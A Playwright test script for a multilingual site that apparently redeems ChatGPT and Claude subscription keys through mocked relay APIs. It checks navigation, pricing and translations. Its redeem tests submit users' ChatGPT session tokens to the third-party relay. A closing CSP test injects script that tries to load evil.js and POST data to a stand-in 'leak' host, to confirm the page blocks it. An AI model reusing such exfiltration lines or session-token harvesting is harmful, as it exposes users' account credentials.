'use strict';
const { chromium } = require('playwright');
const http = require('node:http'), fs = require('node:fs'), path = require('node:path');
const assert = require('node:assert/strict');
// Run with the test environment's Playwright + Chromium. All external requests are mocked.
const root = path.resolve(__dirname, '..');
(async () => {
  const server = http.createServer((req, res) => {
    const file = path.resolve(root, '.' + (new URL(req.url, 'http://localhost').pathname === '/' ? '/index.html' : new URL(req.url, 'http://localhost').pathname));
    if (!file.startsWith(root + path.sep)) { res.writeHead(404); return res.end(); }
    try { res.setHeader('Content-Type', file.endsWith('.html') ? 'text/html; charset=utf-8' : file.endsWith('.svg') ? 'image/svg+xml' : file.endsWith('.png') ? 'image/png' : 'image/jpeg'); res.end(fs.readFileSync(file)); }
    catch { res.writeHead(404); res.end(); }
  });
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  const origin = 'http://127.0.0.1:' + server.address().port;
  let browser;
  try {
    browser = await chromium.launch({ executablePath: '/usr/bin/chromium', headless: true, args: ['--no-sandbox', '--disable-dev-shm-usage'] });
    const context = await browser.newContext({ permissions: ['clipboard-read', 'clipboard-write'] });
    let apiCalls = 0, forbiddenCalls = 0, youtubeCalls = 0;
    const redeemBodies = [];
    await context.route('https://**/*', async route => {
      const url = new URL(route.request().url());
      if (url.origin === 'https://relay.gamepayactivate.com' && url.pathname === '/api/v2/status') {
        const headers = { 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Headers': 'content-type' };
        if (route.request().method() === 'OPTIONS') return route.fulfill({ status: 204, headers });
        apiCalls++;
        const { cloneKey } = route.request().postDataJSON();
        const productName = { 'karina-ABCDEFGH':'ChatGPT Plus', 'karina-CLAUDE01':'Claude Pro', 'karina-OTHER001':'Other Product' }[cloneKey];
        return route.fulfill({ headers, json:{ ok:true, data:{ productName, status:'used', startDate:'2026-12-03', leftDays:23 } } });
      }
      if (url.origin === 'https://relay.gamepayactivate.com' && url.pathname === '/api/v2/check') {
        const headers = { 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Headers': 'content-type' };
        if (route.request().method() === 'OPTIONS') return route.fulfill({ status: 204, headers });
        const { cloneKey } = route.request().postDataJSON();
        const category = ({ 'karina-PLUSUS01':'plus-us', 'karina-PLUSUS02':'plus-us', 'karina-OLDUSA01':'plus-us', 'karina-GOKEY001':'go', 'karina-OLDKEY01':undefined })[cloneKey];
        const dual = cloneKey === 'karina-PLUSUS01' || cloneKey === 'karina-PLUSUS02';
        const credentialKind = dual ? 'uid' : 'chatgpt_session';
        return route.fulfill({ headers, json:{ ok:true, data:{ state:'ok', status:'ready', credentialKind,
          ...(dual && { credentialKinds:['uid', 'chatgpt_session'] }),
          productName:category === 'go' ? 'ChatGPT Go' : 'ChatGPT Plus', category } } });
      }
      if (url.origin === 'https://relay.gamepayactivate.com' && url.pathname === '/api/v2/redeem') {
        const headers = { 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Headers': 'content-type' };
        if (route.request().method() === 'OPTIONS') return route.fulfill({ status:204, headers });
        redeemBodies.push(route.request().postDataJSON());
        return route.fulfill({ headers, json:{ ok:true, data:{ state:'success' } } });
      }
      if (url.origin === 'https://redeem.gamepayhub.shop' && url.pathname === '/api/v1/check') {
        const headers = { 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Headers': 'content-type' };
        if (route.request().method() === 'OPTIONS') return route.fulfill({ status:204, headers });
        const { code } = route.request().postDataJSON();
        const platform = { 'LOCKED-GROK':'grok', 'LOCKED-GEMINI':'gemini', 'LOCKED-X':'x' }[code];
        return route.fulfill({ headers, json:{ code:0, data:{ status:0, platform } } });
      }
      if (url.hostname === 'www.youtube-nocookie.com') { youtubeCalls++; return route.fulfill({ contentType: 'text/html', body: '<!doctype html><title>Mock video</title>' }); }
      forbiddenCalls++; return route.abort();
    });
    const page = await context.newPage(), errors = [];
    page.on('pageerror', error => errors.push(error.message));
    await page.addInitScript(() => {
      window.cspViolations = [];
      document.addEventListener('securitypolicyviolation', event => window.cspViolations.push(event.effectiveDirective));
    });
    const tabs = {
      home: ['#home', '#viewWelcome'],
      guide: ['#howto', '#viewGuide'],
      faq: ['#faq', '#faq'],
      pricing: ['#pricing', '#viewPricing'],
      billing: ['#billing', '#viewBilling'],
      checker: ['#checker', '#viewChecker'],
      redeem: ['#redeem', '#viewWarn'],
    };
    const compactViews = {
      guide: ['#viewGuide > .panel', '#viewGuide .ph', '#viewGuide .gd[data-g="chatgpt"]'],
      billing: ['#viewBilling .billing-page-header', '#billingTitle', '#pairStatus'],
      checker: ['#viewChecker .ck-panel', '#viewChecker .ph', '#viewChecker .ck-list'],
      pricing: ['#viewPricing .pstage', '#viewPricing .ph', '#pricingPlans'],
    };
    const more = page.locator('#mobileNavMore > summary');
    const menu = page.locator('.mobile-nav-menu');
    const warning = page.locator('#viewWarn');
    const confirmWarning = async () => {
      await warning.waitFor();
      assert(!(await page.locator('#wnChk').isChecked()));
      assert(await page.locator('#wnGo').isDisabled());
      await page.locator('#wnChk').check();
      await page.locator('#wnGo').click();
      await page.locator('#viewRedeem').waitFor();
    };
    for (const width of [320, 1280]) {
      await page.setViewportSize({ width, height: 820 });
      await page.goto(origin + '/');
      const nav = page.locator(width <= 600 ? '.bottom-nav' : '.nav .links');
      const navTab = name => nav.locator(`[data-nav="${name}"]`);
      const home = navTab('home');
      const welcome = page.locator('#viewWelcome');
      assert(await welcome.isVisible());
      assert.equal(await welcome.locator('#products').count(), 0);
      assert.equal(await home.getAttribute('aria-current'), 'page');
      if (width <= 600) {
        assert.equal(await page.locator('header .site-nav [data-nav]:visible').count(), 0);
        assert.deepEqual(await nav.locator('[data-nav]:visible').evaluateAll(links =>
          links.map(link => link.dataset.nav)), ['home', 'redeem']);
        assert(await more.isVisible());
        await more.press('Enter');
        await menu.waitFor();
        assert.deepEqual(await menu.locator('[data-nav]:visible').evaluateAll(links =>
          links.map(link => link.dataset.nav)), ['guide', 'faq', 'billing', 'checker', 'pricing']);
        await page.keyboard.press('Tab');
        assert(await navTab('guide').evaluate(link => link === document.activeElement));
        await page.keyboard.press('Escape');
        await menu.waitFor({ state:'hidden' });
        assert(await more.evaluate(summary => summary === document.activeElement));
      }
      await page.evaluate(() => window.scrollTo({ top:400, behavior:'instant' }));
      assert(await page.evaluate(() => scrollY > 0));
      await page.reload();
      await page.waitForFunction(() => scrollY === 0 && document.readyState === 'complete');
      for (const [name, [hash, view]] of Object.entries(tabs)) {
        const tab = navTab(name);
        if (!(await tab.isVisible()) && width <= 600) await more.click();
        const icon = tab.locator('svg use');
        assert.equal(await icon.getAttribute('href'), `#nav-${name}-icon`);
        assert(await icon.evaluate(use => use.getBBox().width > 0));
        await tab.click();
        await page.waitForURL(origin + '/' + hash);
        await page.locator(view).waitFor();
        assert.equal(await tab.getAttribute('aria-current'), 'page');
        assert(!(await menu.isVisible()));
        if (width <= 600 && compactViews[name]) {
          await page.waitForFunction(([surface, heading, card]) => {
            const top = selector => document.querySelector(selector).getBoundingClientRect().top;
            const headerBottom = document.querySelector('header.nav').getBoundingClientRect().bottom;
            return scrollY === 0 && top(surface) - headerBottom <= 12 &&
              top(heading) - headerBottom <= 46 && top(card) - headerBottom <= 250;
          }, compactViews[name]);
        }
        if (name === 'faq') await page.waitForFunction(() =>
          Math.abs(document.querySelector('#faq').getBoundingClientRect().top -
            document.querySelector('header.nav').getBoundingClientRect().bottom - 12) <= 2);
      }
      await confirmWarning();
      await home.click();
      await welcome.waitFor();
      await navTab('redeem').click();
      await confirmWarning();
      await page.evaluate(() => sessionStorage.setItem('wok', '1'));
      await page.reload();
      await confirmWarning();
      await home.click();
      await welcome.waitFor();
      await page.goBack();
      await confirmWarning();
      await home.click();
      await welcome.waitFor();
      await page.waitForFunction(() => scrollY === 0);
      assert.equal(await home.locator('svg').evaluate(svg => getComputedStyle(svg).animationName === 'none'), false);
      await page.emulateMedia({ reducedMotion:'reduce' });
      assert.equal(await home.locator('svg').evaluate(svg => getComputedStyle(svg).animationName), 'none');
      await page.emulateMedia({ reducedMotion:'no-preference' });
    }
    console.log('PASS: mobile More menu, compact page headings and cards, Home without Products, and warning on every Redeem entry');
    await page.goto(origin + '/#billing', { waitUntil: 'networkidle' });
    for (const locale of ['my', 'en', 'th', 'de', 'fr', 'ja', 'ko']) {
      await page.evaluate(value => { lang = value; applyLang(); }, locale);
      for (const width of [320, 390, 768, 1280, 1440]) {
        await page.setViewportSize({ width, height: 1000 });
        assert(await page.locator('#viewBilling').isVisible());
        if (width <= 600) await more.click();
        const links = page.locator('.site-nav [data-nav]:visible, #mobileNavMore > summary:visible');
        assert.equal(await links.count(), width <= 600 ? 8 : 7);
        assert(await links.evaluateAll(nodes => nodes.every(node => {
          const b = node.getBoundingClientRect();
          return b.left >= 0 && b.right <= innerWidth + 1 && b.height >= 44 && node.textContent.trim().length > 0;
        })));
        if (width <= 600) await page.keyboard.press('Escape');
        assert(await page.locator('#viewBilling').evaluate(el => [...el.querySelectorAll('input,button,dd,h2')].every(node => { const b = node.getBoundingClientRect(); return b.left >= 0 && b.right <= innerWidth + 1; })));
      }
    }
    assert.deepEqual(await page.evaluate(() => cspViolations), []);
    console.log('PASS: 7 languages / 5 viewport sizes; no normal CSP violations');
    await page.evaluate(() => { lang = 'en'; applyLang(); });
    await page.evaluate(() => navigator.clipboard.writeText('karina-ABCDEFGH'));
    await page.locator('[data-pair-paste="pairClone"]').click();
    await page.waitForFunction(() => document.querySelector('#pairClone').value === 'karina-ABCDEFGH');
    await page.locator('#pairStatusCheck').click();
    await page.waitForFunction(() => document.querySelector('#pairPublicProduct').textContent === 'ChatGPT Plus');
    const billingLogo = page.locator('#billingProductIcon img:visible');
    await page.waitForFunction(() => document.querySelector('#billingProductIcon img:not([hidden])')?.naturalWidth > 0);
    assert.equal(await billingLogo.getAttribute('src'), 'logos/chatgpt.png');
    assert.match(await page.locator('#pairPublicLeft').textContent(), /23/);
    for (const [code, product] of [['CLAUDE01', 'Claude Pro'], ['OTHER001', 'Other Product']]) {
      await page.locator('#pairClone').fill(`karina-${code}`);
      assert.equal(await billingLogo.count(), 0);
      assert(await page.locator('#billingProductIcon svg').isVisible());
      await page.locator('#pairStatusCheck').click();
      await page.waitForFunction(name => document.querySelector('#pairPublicProduct').textContent === name, product);
      if (code === 'CLAUDE01') assert.equal(await billingLogo.getAttribute('src'), 'logos/claude.png');
      else assert(await page.locator('#billingProductIcon svg').isVisible());
    }
    assert.equal(apiCalls, 3);
    console.log('PASS: Paste, billing days and product logos from mock relay status');
    await page.setViewportSize({ width:320, height:844 });
    await page.goto(origin + '/#products');
    await page.locator('#viewPricing').waitFor();
    await page.goto(origin + '/#guide');
    await page.locator('#viewGuide').waitFor();
    await page.goto(origin + '/#home');
    assert.equal(await page.locator('#products').count(), 0);
    await page.locator('#viewWelcome .cta[href="#redeem"]').click();
    const categorySurfaces = selector => page.locator(selector).evaluateAll(groups => groups.map(group => {
      const card = group.querySelector('.redeem-category');
      return [getComputedStyle(group).backgroundColor, getComputedStyle(group).backgroundImage,
        getComputedStyle(card).backgroundColor, getComputedStyle(card).backgroundImage,
        getComputedStyle(card).boxShadow, getComputedStyle(card, '::after').content];
    }));
    await page.locator('#warningTitle').waitFor();
    assert(await page.locator('#viewWarn .wn').evaluate(warning => {
      const headerBottom = document.querySelector('header.nav').getBoundingClientRect().bottom;
      const heading = warning.querySelector('h2').getBoundingClientRect();
      const text = warning.querySelector('.wn-sub').getBoundingClientRect();
      return warning.getBoundingClientRect().top - headerBottom <= 12 &&
        heading.top - headerBottom <= 60 && text.top - heading.bottom <= 10;
    }));
    await confirmWarning();
    await page.locator('[data-redeem-category="go-cl"]').click();
    await page.waitForFunction(() => {
      const headerBottom = document.querySelector('header.nav').getBoundingClientRect().bottom;
      const tabs = document.querySelector('#viewRedeem .logorow').getBoundingClientRect();
      const form = document.querySelector('#redeem').getBoundingClientRect();
      const features = document.querySelector('#viewRedeem .feats').getBoundingClientRect();
      const order = document.querySelector('#oldTok').getBoundingClientRect();
      return tabs.top - headerBottom <= 12 && form.top - tabs.bottom <= 12 && features.top > order.bottom;
    });
    console.log('PASS: mobile warning and redemption form sit near the header');
    assert.equal(await page.locator('#redeemCategoryLabel').textContent(), 'Chat GPT GO · Chile');
    const readRedeemColors = () => page.locator('#redeem').evaluate(form => [
      getComputedStyle(form).backgroundColor,
      getComputedStyle(form).backgroundImage,
      getComputedStyle(form.querySelector('#btnCheck')).backgroundImage,
      getComputedStyle(form.querySelector('.steps .on')).backgroundColor
    ]);
    const initialColors = await readRedeemColors();
    assert.equal(initialColors[0], 'rgb(244, 251, 247)');
    assert(initialColors[2].includes('rgb(33, 107, 81)'));
    assert.equal(initialColors[3], 'rgb(36, 116, 90)');
    await page.evaluate(() => {
      window.redeemLogoNodes = [...document.querySelectorAll('#brandMark [data-brand-logo], #viewRedeem .logorow .lp img')];
    });
    const changeCategory = page.getByRole('button', { name:'Change category' });
    assert((await changeCategory.boundingBox()).height >= 44);
    assert.equal(await changeCategory.evaluate(button => getComputedStyle(button).color), 'rgb(255, 255, 255)');
    for (const service of ['grok', 'gemini', 'x']) {
      const tab = page.locator(`#viewRedeem .lp[data-p="${service}"]`);
      assert(await tab.isDisabled());
      assert.equal(await tab.locator('.lock-label').textContent(), 'Locked');
      assert.equal(await tab.locator('.lock-label').evaluate(label => getComputedStyle(label).backgroundColor), 'rgb(228, 241, 255)');
      assert((await tab.boundingBox()).x + (await tab.boundingBox()).width <= 320);
      await tab.dispatchEvent('click');
      assert.equal(await tab.getAttribute('aria-pressed'), 'false');
      assert.deepEqual(await readRedeemColors(), initialColors);
      await page.locator('#code').fill(`LOCKED-${service.toUpperCase()}`);
      await page.locator('#btnCheck').click();
      await page.waitForFunction(() => document.querySelector('#m1').textContent === 'This key type is not supported on this site.');
      assert(!(await page.locator('#s2').isVisible()));
    }
    const grokTab = page.locator('#viewRedeem .lp[data-p="grok"]');
    assert.deepEqual(await grokTab.evaluate(button => {
      const style = getComputedStyle(button);
      return [style.backgroundColor, style.color, style.opacity];
    }), ['rgb(32, 34, 39)', 'rgb(255, 255, 255)', '1']);
    assert.equal(await page.locator('#redeem').evaluate(panel => {
      const before = panel.dataset.theme;
      panel.dataset.theme = 'grok';
      const color = getComputedStyle(panel.querySelector('#s1 h2')).color;
      panel.dataset.theme = before;
      return color;
    }), 'rgb(245, 245, 245)');
    await page.evaluate(() => { lang = 'my'; applyLang(); });
    assert.equal(await grokTab.locator('.lock-label').textContent(), 'ပိတ်ထား');
    await page.evaluate(() => { lang = 'en'; applyLang(); });
    for (const service of ['claude', 'chatgpt']) {
      const tab = page.locator(`#viewRedeem .lp[data-p="${service}"]`);
      await tab.click();
      assert.equal(await tab.getAttribute('aria-pressed'), 'true');
      assert.equal(await page.locator('#brandMark [data-brand-logo]:visible').count(), 1);
      assert.equal(await page.locator('#brandMark [data-brand-logo]:visible').getAttribute('data-brand-logo'), service);
      const colors = await readRedeemColors();
      if (service === 'claude') {
        assert.equal(colors[0], 'rgb(251, 246, 238)');
        assert(colors[2].includes('rgb(207, 106, 69)'));
      } else {
        assert.deepEqual(colors, initialColors);
      }
      assert(await page.evaluate(() => window.redeemLogoNodes.every(node => node.isConnected)));
    }
    await page.locator('[data-redeem-category="go-eg"]').click();
    assert.deepEqual(await readRedeemColors(), initialColors);
    await page.locator('#redeemChangeCategory').click();
    await page.locator('#redeemCategories').waitFor();
    assert.equal(await page.evaluate(() => document.activeElement.id), 'redeemCategoryTitle');
    await page.mouse.move(0, 0);
    const greenSurfaces = await categorySurfaces('#redeemCategories .redeem-category-group');
    for (const surface of greenSurfaces) {
      assert.deepEqual(surface.slice(0, 5), ['rgba(0, 0, 0, 0)', 'none', 'rgb(227, 243, 233)', 'none', 'none']);
    }
    assert(!(await page.locator('#code').isVisible()));
    const redeemRows = page.locator('#redeemCategories [data-redeem-category]');
    assert.equal(await redeemRows.count(), 5);
    for (const width of [320, 768]) {
      await page.setViewportSize({ width, height:844 });
      assert(await redeemRows.evaluateAll(rows => {
        const boxes = rows.map(row => row.getBoundingClientRect());
        return boxes.every((box, i) => box.height >= 44 && (i === 0 || box.top >= boxes[i - 1].bottom));
      }));
      assert(await redeemRows.evaluateAll(rows => rows.every(row => getComputedStyle(row).borderRadius === '999px')));
      assert((await page.locator('#redeemCategories').boundingBox()).height <= 320);
    }
    await page.setViewportSize({ width:320, height:844 });
    const proRow = page.locator('#redeemCategories [data-redeem-category="pro"]');
    assert.equal(await proRow.locator('.redeem-category-country').textContent(), 'Philippines');
    assert.equal(await proRow.locator('.redeem-category-flag').textContent(), '🇵🇭');
    await page.locator('[data-redeem-category="plus-ph"]').click();
    assert.equal(await page.evaluate(() => document.activeElement.id), 'redeemKeyTitle');
    assert(await page.locator('#code').isVisible());
    await page.locator('#code').fill('karina-PLUSUS01');
    await page.locator('#btnCheck').click();
    await page.locator('#redeemSwitchCategory').waitFor();
    assert(!(await page.locator('#s2').isVisible()));
    await page.locator('#redeemSwitchCategory').click();
    assert.equal(await page.locator('#code').inputValue(), 'karina-PLUSUS01');
    assert.equal(await page.locator('#redeemCategoryLabel').textContent(), 'Chat GPT Plus · USA');
    await page.locator('#btnCheck').click();
    await page.locator('#s2').waitFor();
    assert(await page.locator('#uidGuide').isVisible());
    assert.deepEqual(await page.locator('#uidGuide code').allTextContents(), ['"account":{"id":"', '"planType"']);
    assert(await page.getByLabel('ChatGPT Account ID (UID)', { exact:true }).isVisible());
    assert(!(await page.locator('#credArea').isVisible()));
    const methods = page.locator('#plusUsMethods');
    assert(await methods.getByRole('radio', { name:'UID', exact:true }).isChecked());
    await page.locator('#consent').check();
    await page.locator('#credInput').fill('{"accessToken":"fake-session"}');
    await page.locator('#btnRedeem').click();
    assert.equal(redeemBodies.length, 0);
    const uid = '3f2504e0-4f89-41d3-9a0c-0305e82c3301';
    await page.locator('#credInput').fill(uid.toUpperCase());
    await page.locator('#btnRedeem').click();
    await page.locator('#s3').waitFor();
    assert.deepEqual(redeemBodies, [{ cloneKey:'karina-PLUSUS01', credential:uid, consent:true }]);
    await page.reload();
    await confirmWarning();
    await page.locator('[data-redeem-category="plus-us"]').click();
    await page.locator('#code').fill('karina-PLUSUS02');
    await page.locator('#btnCheck').click();
    await methods.waitFor();
    await page.locator('#credInput').fill(uid);
    await page.locator('#consent').check();
    await methods.getByText('Session', { exact:true }).click();
    assert(await page.locator('#credArea').isVisible());
    assert(!(await page.locator('#uidGuide').isVisible()));
    assert(await page.locator('#plusUsGmailHint').isVisible());
    assert(!(await page.locator('#consent').isChecked()));
    assert.equal(await page.locator('#credInput').inputValue(), '');
    const session = { accessToken:'fake-session', user:{ email:'owner@example.invalid' }, account:{ id:uid } };
    await page.locator('#credArea').fill(JSON.stringify(session));
    await page.locator('#consent').check();
    await page.locator('#btnRedeem').click();
    await page.locator('#s3').waitFor();
    assert.deepEqual(redeemBodies[1], { cloneKey:'karina-PLUSUS02', credential:session, consent:true });
    await page.reload();
    await confirmWarning();
    await page.locator('[data-redeem-category="plus-us"]').click();
    await page.locator('#code').fill('karina-OLDUSA01');
    await page.locator('#btnCheck').click();
    await page.locator('#s2').waitFor();
    assert(await page.locator('#credArea').isVisible());
    assert(!(await methods.isVisible()));
    for (const category of ['go-eg', 'go-cl', 'plus-ph']) {
      await page.reload();
      await confirmWarning();
      await page.locator(`[data-redeem-category="${category}"]`).click();
      await page.locator('#code').fill(category === 'plus-ph' ? 'karina-OLDKEY01' : 'karina-GOKEY001');
      await page.locator('#btnCheck').click();
      await page.locator('#s2').waitFor();
      assert(await page.locator('#credArea').isVisible());
      assert(!(await page.locator('#uidGuide').isVisible()));
    }
    await page.reload();
    await confirmWarning();
    await page.locator('[data-redeem-category="pro"]').click();
    await page.locator('#redeemCategoryLabel').waitFor();
    assert.equal(await page.locator('#redeemCategoryLabel').textContent(), 'Chat GPT Pro · Philippines');
    assert(await page.locator('#code').isVisible());
    await page.goto(origin + '/#howto');
    const tutorialIcon = page.locator('#viewGuide [data-vid="chatgpt"] .gplay');
    await tutorialIcon.waitFor();
    assert.equal(await tutorialIcon.evaluate(icon => getComputedStyle(icon).backgroundColor), 'rgb(231, 245, 236)');
    const tutorialTab = page.locator('#viewGuide .glogorow [data-g="chatgpt"]');
    assert((await tutorialTab.evaluate(tab => getComputedStyle(tab).backgroundImage)).includes('rgb(231, 245, 236)'));
    assert.equal(await tutorialTab.evaluate(tab => getComputedStyle(tab).outlineColor), 'rgb(36, 116, 90)');
    await page.goto(origin + '/#billing');
    console.log('PASS: category gating, Plus mismatch recovery, both Go cards and older relay compatibility');

    await page.goto(origin + '/#pricing');
    await page.evaluate(() => { lang = 'en'; applyLang(); });
    const cards = page.locator('#pricingPlans .pricing-plan');
    const prices = cards.locator('.pricing-plan-price');
    assert.equal(await cards.locator('.pricing-voucher-art').count(), 7);
    assert.deepEqual(await cards.locator('.pricing-voucher-label [data-i]').allTextContents(), Array(7).fill('Gift card'));
    assert.deepEqual(await page.locator('#pricingCurrencies label > span').allTextContents(), ['$USD', '€EUR', '£GBP', 'KsMMK', '฿THB', '¥CNY']);
    assert.deepEqual(await cards.locator('h3').allTextContents(), [
      'ChatGPT Plus', 'ChatGPT Plus', 'ChatGPT Go', 'ChatGPT Go', 'ChatGPT Pro 100', 'ChatGPT Pro 200', 'ChatGPT Pro 500'
    ]);
    assert.deepEqual(await cards.locator('[data-duration-months]').allTextContents(), Array(7).fill('1 Month'));
    assert.deepEqual(await prices.allTextContents(), ['$16.60', '$18.50', '$4.60', '$4.80', '$90.00', '$150.00', '$430.00']);
    for (const [code, firstPrice] of [['EUR','€15.29'], ['GBP','£12.76'], ['MMK','MMK 87,980'], ['THB','THB 562.24'], ['CNY','CN¥110.76'], ['USD','$16.60']]) {
      await page.locator('#pricingCurrencies label', { hasText:code }).click();
      assert(await page.getByRole('radio', { name:code, exact:true }).isChecked());
      assert.equal(await prices.first().textContent(), firstPrice);
    }
    await page.locator('#pricingCurrencies label', { hasText:'MMK' }).click();
    assert.match(await page.locator('#pricingRate').textContent(), /1 USD = 5,300 MMK/);
    assert.deepEqual(await prices.allTextContents(), ['87,980','98,050','24,380','25,440','477,000','795,000','2,279,000'].map(amount => 'MMK '+amount));
    await page.reload();
    assert(await page.getByRole('radio', { name:'MMK', exact:true }).isChecked());
    for (const locale of ['my', 'en', 'th', 'de', 'fr', 'ja', 'ko']) {
      await page.evaluate(value => { lang = value; applyLang(); }, locale);
      for (const width of [320, 768]) {
        await page.setViewportSize({ width, height:900 });
        assert.equal(await page.locator('#pricingPlans').evaluate(grid => getComputedStyle(grid).gridTemplateColumns.split(' ').length), width === 320 ? 2 : 3);
        assert(await page.locator('#viewPricing').evaluate(panel =>
          [...panel.querySelectorAll('.pricing-plan, .pricing-plan-price, .pricing-voucher-label, .pricing-currency-grid label')].every(el => {
            const box = el.getBoundingClientRect();
            return box.left >= 0 && box.right <= innerWidth + 1 && el.scrollWidth <= el.clientWidth + 1;
          })));
      }
    }
    console.log('PASS: 7 plans, 6 instant currencies, saved preference, and responsive pricing in 7 languages');

    await page.goto(origin + '/#faq');
    await page.evaluate(() => { lang = 'en'; applyLang(); });
    const lockedFaq = page.locator('#faqLockedServices');
    await lockedFaq.locator('summary').click();
    assert(await lockedFaq.locator('p').isVisible());
    assert.deepEqual(await lockedFaq.locator('li').allTextContents(), ['Grok', 'X', 'Gemini']);
    await page.waitForFunction(() => [...document.querySelectorAll('#faqLockedServices img')]
      .filter(img => img.complete && img.naturalWidth > 0).length === 3);
    for (const locale of ['en', 'my', 'th', 'de', 'fr', 'ja', 'ko']) {
      await page.evaluate(value => { lang = value; applyLang(); }, locale);
      assert.match(await lockedFaq.locator('summary').textContent(), /Grok.*X.*Gemini/);
      assert.match(await lockedFaq.locator('p').textContent(), /Volume One[\s\S]+Grokbot[\s\S]+Cursor[\s\S]+Volume Two/);
    }
    console.log('PASS: locked-services FAQ, three logos, and Volume One/Two copy in 7 languages');
    await page.goto(origin + '/#billing');

    await page.evaluate(() => {
      const normal = document.createElement('img'); normal.id = 'missing-normal-logo'; normal.src = '/logos/no-such-normal.png'; document.body.append(normal);
      const gemini = document.createElement('img'); gemini.dataset.logoFallback = 'gemini'; gemini.src = '/logos/no-such-gemini.png';
      const holder = document.createElement('div'); holder.id = 'missing-gemini-logo'; holder.append(gemini); document.body.append(holder);
    });
    await page.waitForFunction(() => !document.querySelector('#missing-normal-logo') && document.querySelector('#missing-gemini-logo i')?.textContent === 'G');
    assert.deepEqual(await page.evaluate(() => cspViolations), []);
    console.log('PASS: dynamic logo fallbacks work without inline event handlers');
    const videoLoaded = page.waitForEvent('requestfinished', { predicate: req => req.url().includes('youtube-nocookie.com') });
    await page.evaluate(() => {
      const frame = document.createElement('iframe'); frame.src = 'https://www.youtube-nocookie.com/embed/FAKEVIDEO01'; document.body.append(frame);
    });
    await videoLoaded;
    assert.equal(youtubeCalls, 1);
    assert.deepEqual(await page.evaluate(() => cspViolations), []);
    console.log('PASS: approved video frame origin remains allowed (mock only)');
    await page.evaluate(async () => {
      const script = document.createElement('script'); script.textContent = 'window.injectedScriptRan = true'; document.body.append(script);
      const button = document.createElement('button'); button.setAttribute('onclick', 'window.injectedHandlerRan = true'); document.body.append(button); button.click();
      const external = document.createElement('script'); external.src = 'https://blocked.example.invalid/evil.js'; document.body.append(external);
      const base = document.createElement('base'); base.href = 'https://blocked.example.invalid/'; document.head.append(base);
      const image = document.createElement('img'); image.src = 'https://blocked.example.invalid/leak.png'; document.body.append(image);
      try { await fetch('https://blocked.example.invalid/leak', { method: 'POST', body: 'FAKE-ONLY-DATA' }); } catch {}
    });
    await page.waitForFunction(() => ['script-src-elem', 'script-src-attr', 'base-uri', 'img-src', 'connect-src'].every(rule => cspViolations.includes(rule)));
    assert.equal(await page.evaluate(() => !!window.injectedScriptRan || !!window.injectedHandlerRan), false);
    assert.equal(await page.evaluate(() => document.baseURI), origin + '/#billing');
    assert.equal(forbiddenCalls, 0);
    assert.deepEqual(errors, []);
    console.log('PASS: injected scripts/handlers, unapproved network/image and base URL changes blocked before network');
    await context.close();
  } finally { if (browser) await browser.close(); await new Promise(resolve => server.close(resolve)); }
})().catch(error => { console.error(error); process.exitCode = 1; });
